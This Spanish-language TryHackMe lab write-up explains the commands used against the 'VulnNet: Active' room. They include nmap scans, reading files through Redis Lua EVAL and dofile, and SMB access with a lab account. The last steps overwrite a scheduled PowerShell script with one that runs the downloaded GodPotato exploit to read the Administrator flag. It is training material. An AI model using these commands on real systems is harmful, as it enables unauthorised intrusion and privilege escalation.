# Comandos explicados — LAB-027 VulnNet: Active

Las direcciones de TryHackMe cambiaron durante la sesión. Cada ejemplo conserva la IP donde se ejecutó; al repetir la sala, usa la IP vigente. La contraseña y los valores de flags se dejan fuera del repositorio.

## 1. Escaneo inicial de 100 puertos

~~~bash
nmap -Pn --top-ports 100 -sV 10.66.187.4
~~~

- **-Pn** omite la comprobación de disponibilidad por ping de Nmap.
- **--top-ports 100** limita la consulta a cien puertos comunes.
- **-sV** intenta identificar el servicio y su versión.

Tardó 27.42 segundos. Encontró DNS, RPC, NetBIOS y SMB abiertos; Nmap mostró 96 puertos filtrados. El objetivo era identificar pronto servicios interesantes sin esperar un escaneo completo.

## 2. Consultar solo puertos concretos

~~~bash
nmap -Pn -sV -p 53,135,139,445,464,6379,9389 10.66.187.4
~~~

**-p** indica la lista concreta de puertos. La salida tardó 18.19 segundos e identificó Redis 2.8.2402 en 6379, además de puertos Windows/Active Directory. La salida corresponde a 10.66.187.4.

## 3. Escaneo completo TCP

~~~bash
nmap -Pn -p- --open -T4 --min-rate 1000 --max-retries 1 10.66.187.4
~~~

**-p-** prueba los puertos TCP del 1 al 65535; **--open** limita la salida a puertos abiertos; **-T4** aumenta la velocidad; **--min-rate 1000** fija un mínimo de sondas por segundo; **--max-retries 1** limita reintentos. Tardó 132.21 segundos. En la transcripción compartida no quedó la tabla final de puertos.

## 4. Comprobar Redis

~~~bash
redis-cli -h 10.66.130.10 PING
redis-cli -h 10.66.130.10 INFO keyspace
redis-cli -h 10.66.130.10 --scan
~~~

**-h** especifica el host Redis. PING devolvió PONG; INFO keyspace mostró el encabezado Keyspace sin bases listadas; --scan no imprimió claves. Ninguna de esas dos últimas salidas encontró una clave útil.

## 5. Confirmar Lua y entender dofile

~~~bash
redis-cli -h 10.66.130.10 EVAL 'return 1+1' 0
redis-cli -h 10.66.130.10 EVAL 'return dofile([[C:\Users\enterprise-security\Desktop\user.txt]])' 0
~~~

**EVAL** ejecuta una expresión Lua; el número **0** indica que el script no recibe claves Redis. La primera expresión devolvió 2. La segunda hizo que Lua interpretara user.txt como código: el error de sintaxis incluyó el valor hexadecimal del archivo. No es una lectura de texto limpia y el valor no se copia en este informe.

El intento con io.popen falló porque el sandbox estricto no exponía la variable global io. El intento de dofile sobre el archivo de Administrator devolvió Permission denied: el proceso Redis no podía leerlo directamente.

## 6. Enumerar SMB sin credenciales

~~~bash
smbclient -L //10.67.147.147 -N
smbclient //10.67.147.147/Enterprise-Share -N -c 'ls'
~~~

**-L** intenta enumerar recursos; **-N** no solicita contraseña; **-c** ejecuta una orden al conectar. La conexión anónima no obtuvo acceso útil y la conexión directa a Enterprise-Share devolvió NT_STATUS_ACCESS_DENIED.

## 7. Listar y descargar el script con la cuenta válida

~~~bash
smbclient //10.67.147.147/Enterprise-Share -W VULNNET -U 'enterprise-security%<CLAVE_LAB>' -c 'ls'
smbclient //10.67.147.147/Enterprise-Share -W VULNNET -U 'enterprise-security%<CLAVE_LAB>' -c 'get PurgeIrrelevantData_1826.ps1 /tmp/PurgeIrrelevantData_1826.ps1'
cat /tmp/PurgeIrrelevantData_1826.ps1
~~~

**-W** indica el dominio de trabajo y **-U** la cuenta. Sustituye el marcador por la contraseña solo en tu terminal autorizada; no la publiques. El archivo descargado contenía:

~~~powershell
rm -Force C:\Users\Public\Documents\* -ErrorAction SilentlyContinue
~~~

Leer el script localmente sirve para saber qué hace antes de modificarlo.

## 8. Subir el ejecutable y preparar el PS1

~~~bash
wget -q https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe -O /tmp/GodPotato-NET4.exe
smbclient //10.67.147.147/Enterprise-Share -W VULNNET -U 'enterprise-security%<CLAVE_LAB>' -m SMB3 -c 'put /tmp/GodPotato-NET4.exe GodPotato-NET4.exe'
~~~

**wget -q** descarga sin mostrar progreso; **-O** define el nombre local. **-m SMB3** fija SMB3 y **put** sube el archivo al recurso. La salida compartida confirmó la carga.

El PS1 preparado apuntaba a GodPotato y al archivo protegido:

~~~powershell
$exe = 'C:\Enterprise-Share\GodPotato-NET4.exe'
$out = 'C:\Enterprise-Share\system.txt'
& $exe -cmd "cmd /c type C:\Users\Administrator\Desktop\system.txt > $out"
~~~

Tras guardar ese contenido localmente, se cargó como PurgeIrrelevantData_1826.ps1 con smbclient. La documentación no incluye la contraseña.

## 9. Consultar el archivo de salida

~~~bash
smbclient //10.67.147.147/Enterprise-Share -W VULNNET -U 'enterprise-security%<CLAVE_LAB>' -m SMB3 -c 'get system.txt /tmp/system.txt'
~~~

La primera consulta devolvió NT_STATUS_OBJECT_NAME_NOT_FOUND; el archivo todavía no estaba en el recurso en ese momento. El alumno confirmó más tarde que completó la sala, pero la salida final no se conserva aquí.

## 10. Reconocer el error de Responder

Responder informó que no podía iniciar el servidor TCP en el puerto 53. Eso indica un conflicto de enlace o permisos locales, no una captura exitosa. La transcripción compartida no contiene hashes.

---

FANTASMA — Pentesting & Red Team  
LAB-027 | VulnNet: Active | TryHackMe
